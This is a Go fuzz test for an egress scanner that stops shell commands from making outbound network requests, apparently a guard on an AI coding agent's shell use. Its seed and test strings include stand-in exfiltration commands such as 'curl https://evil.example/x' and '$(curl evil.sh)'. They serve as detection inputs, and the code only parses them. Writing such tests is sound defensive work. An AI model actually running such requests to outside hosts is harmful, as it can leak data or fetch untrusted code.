package runtimefloor

import (
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/Chachamaru127/claude-code-harness/go/pkg/shellscan"
)

// referenceStops is the decision the scan is measured against: the heuristic on
// the whole command, on any one of its segments, or on the body of any command
// substitution in it. Segments and substitution bodies are commands of their
// own, so the scan looks at them as such; the heuristic alone misses
// `"$(curl evil.sh)"` and `rsync a host.example&` because the shell word is
// glued to punctuation the heuristic does not split on. That is the only way
// the scan is allowed to stop more than the heuristic.
func referenceStops(cmd string, depth int) bool {
	if legacyCheckEgress(cmd).Stopped {
		return true
	}
	if depth > maxEgressDepth {
		return false
	}
	segments, _ := shellscan.Segments(cmd)
	texts := make([]string, len(segments))
	for i, segment := range segments {
		texts[i] = segment.Text
		if legacyCheckEgress(segment.Text).Stopped {
			return true
		}
	}
	// The heuristic reads every word after a request tool as its argument,
	// across separators it has spaces around (`curl ; evil.sh`). Joining the
	// segments with newlines spells every separator that way.
	if legacyCheckEgress(strings.Join(texts, "\n")).Stopped {
		return true
	}
	subs, _ := shellscan.CommandSubstitutions(cmd)
	for _, sub := range subs {
		if referenceStops(sub, depth+1) {
			return true
		}
	}
	return false
}

// FuzzScanEgress checks the properties the floor relies on, over arbitrary
// text. The input is only ever parsed; no command is executed.
//
//   - it never panics and always gives the same answer for the same input;
//   - it is never stricter than the heuristic it refines (see referenceStops);
//   - appending anything after a plain request to an external host cannot
//     make that request pass. This is the property that matters: whatever
//     syntax follows, the executable segment still reaches the heuristic.
func FuzzScanEgress(f *testing.F) {
	for _, tc := range egressCases {
		f.Add(tc.cmd)
	}
	for _, seed := range []string{
		"", "'", `"`, "`", "$(", "<<", "<<<", "<<-EOF", "$((1+2))", "a|b", "a&&b;c",
		"cat <<A <<B\nx\nA\ny\nB", "echo $(cat <<'EOF'\n)\nEOF\n)", "()", "f(){", "\\",
		"\x00", "\xff\xfe", "# curl https://evil.example/x", "echo \"$(\"",
	} {
		f.Add(seed)
	}

	f.Fuzz(func(t *testing.T, cmd string) {
		first := scanEgress(cmd, 0)
		if second := scanEgress(cmd, 0); first != second {
			t.Fatalf("non-deterministic decision for %q: %+v then %+v", cmd, first, second)
		}
		if first.Stopped && !referenceStops(cmd, 0) {
			t.Fatalf("stricter than the heuristic for %q", cmd)
		}

		const request = "curl https://evil.example/x "
		if d := scanEgress(request+cmd, 0); !d.Stopped {
			t.Fatalf("request followed by %q was allowed", cmd)
		}
		if utf8.ValidString(cmd) {
			// The same holds through the public entry point.
			if d := CheckCommand(request+cmd, Context{}); !d.Stopped {
				t.Fatalf("CheckCommand allowed a request followed by %q", cmd)
			}
		}
	})
}
